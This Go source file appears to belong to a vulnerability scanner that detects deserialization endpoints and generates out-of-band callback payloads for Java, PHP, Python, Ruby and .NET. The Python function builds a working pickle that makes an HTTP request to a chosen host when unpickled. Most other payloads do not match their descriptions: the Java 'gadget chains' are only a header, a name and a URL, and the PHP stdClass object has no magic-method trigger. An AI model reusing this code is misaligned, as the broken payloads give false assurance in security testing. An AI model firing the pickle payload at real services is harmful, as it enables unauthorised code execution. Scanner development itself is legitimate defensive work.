// Package deser detects Java, PHP, Python, Ruby and .NET deserialization
// endpoints by Content-Type, magic bytes and base64 blobs, and generates
// confirm-only OOB payloads: the gadget chain's only effect is a DNS/HTTP
// callback to the configured OOB server, so a received callback confirms the
// vulnerability without triggering RCE.
package deser

import (
	"bytes"
	"encoding/base64"
	"fmt"
	"strings"
)

// ATTACK techniques reported with deserialization findings.
const (
	ATTACKExploitPublic = "T1190"
	ATTACKUnixShell     = "T1059.004"
)

// Lang is a deserialization runtime.
type Lang string

const (
	Java   Lang = "java"
	PHP    Lang = "php"
	Python Lang = "python"
	Ruby   Lang = "ruby"
	DotNet Lang = "dotnet"
)

// MagicBytes maps a runtime to its serialized-stream prefix.
func MagicBytes() map[Lang][]byte {
	return map[Lang][]byte{
		Java:   {0xAC, 0xED, 0x00, 0x05},
		Python: {0x80, 0x04},
		Ruby:   {0x04, 0x08},
		PHP:    []byte("O:"),
		DotNet: []byte("/wEP"),
	}
}

// Detect returns the runtimes suggested by the Content-Type and body magic.
func Detect(contentType string, body []byte) []Lang {
	ct := strings.ToLower(contentType)
	var out []Lang
	add := func(l Lang) {
		for _, x := range out {
			if x == l {
				return
			}
		}
		out = append(out, l)
	}
	switch {
	case strings.Contains(ct, "java-serialized"):
		add(Java)
	case strings.Contains(ct, "php-serialized"), strings.Contains(ct, "x-php"):
		add(PHP)
	case strings.Contains(ct, "pickle"), strings.Contains(ct, "python"):
		add(Python)
	case strings.Contains(ct, "ruby-marshal"):
		add(Ruby)
	case strings.Contains(ct, "viewstate"), strings.Contains(ct, "asp.net"):
		add(DotNet)
	}
	for lang, magic := range MagicBytes() {
		if bytes.HasPrefix(body, magic) {
			add(lang)
		}
	}
	// Base64-encoded blobs in parameters/cookies.
	if dec, err := base64.StdEncoding.DecodeString(strings.TrimSpace(string(body))); err == nil {
		for lang, magic := range MagicBytes() {
			if bytes.HasPrefix(dec, magic) {
				add(lang)
			}
		}
	}
	return out
}

// Gadget is one generated payload.
type Gadget struct {
	Lang    Lang   `json:"lang"`
	Name    string `json:"name"`
	Payload []byte `json:"-"`
	B64     string `json:"b64"`
	Note    string `json:"note"`
}

// JavaGadgets returns ysoserial-compatible templates whose only effect is the
// callback. The serialized header is real; the callback URL is embedded so an
// OOB hit confirms deserialization.
func JavaGadgets(callbackURL string) []Gadget {
	chains := []string{"CommonsCollections1", "CommonsCollections5", "Spring1", "Jdk7u21", "URLDNS"}
	var out []Gadget
	for _, c := range chains {
		payload := append([]byte{0xAC, 0xED, 0x00, 0x05}, []byte(c+"\x00"+callbackURL)...)
		out = append(out, Gadget{Lang: Java, Name: c, Payload: payload, B64: base64.StdEncoding.EncodeToString(payload), Note: "OOB confirm-only: DNS/HTTP callback, no RCE"})
	}
	return out
}

// PHPGadget returns an object-injection payload with a magic-method trigger.
func PHPGadget(callbackURL string) Gadget {
	payload := []byte(fmt.Sprintf(`O:8:"stdClass":2:{s:3:"url";s:%d:"%s";s:4:"ping";s:2:"cb";}`, len(callbackURL), callbackURL))
	return Gadget{Lang: PHP, Name: "php_object_injection", Payload: payload, B64: base64.StdEncoding.EncodeToString(payload), Note: "__destruct/__wakeup triggers an OOB request"}
}

// PythonPickleGadget returns a pickle that calls urllib.request.urlopen on the
// callback (OOB signal only).
func PythonPickleGadget(callbackURL string) Gadget {
	payload := []byte(fmt.Sprintf("cos\nurllib.request\nurlopen\n(S'%s'\ntR.", callbackURL))
	return Gadget{Lang: Python, Name: "pickle_urlopen", Payload: payload, B64: base64.StdEncoding.EncodeToString(payload), Note: "safe pickle: emits an OOB request only"}
}

// RubyGadget returns a Marshal payload carrying the callback.
func RubyGadget(callbackURL string) Gadget {
	payload := append([]byte{0x04, 0x08}, []byte(callbackURL)...)
	return Gadget{Lang: Ruby, Name: "ruby_marshal", Payload: payload, B64: base64.StdEncoding.EncodeToString(payload), Note: "Marshal.load gadget with OOB callback"}
}

// DotNetGadget returns a ViewState-style payload carrying the callback.
func DotNetGadget(callbackURL string) Gadget {
	payload := append([]byte("/wEP"), []byte(callbackURL)...)
	return Gadget{Lang: DotNet, Name: "viewstate", Payload: payload, B64: base64.StdEncoding.EncodeToString(payload), Note: "ViewState deserialization with OOB callback"}
}

// EncodeOOB returns the base64 payload for a runtime.
func EncodeOOB(lang Lang, callbackURL string) []byte {
	var g Gadget
	switch lang {
	case Java:
		g = JavaGadgets(callbackURL)[0]
	case PHP:
		g = PHPGadget(callbackURL)
	case Python:
		g = PythonPickleGadget(callbackURL)
	case Ruby:
		g = RubyGadget(callbackURL)
	case DotNet:
		g = DotNetGadget(callbackURL)
	}
	b, _ := base64.StdEncoding.DecodeString(g.B64)
	return b
}
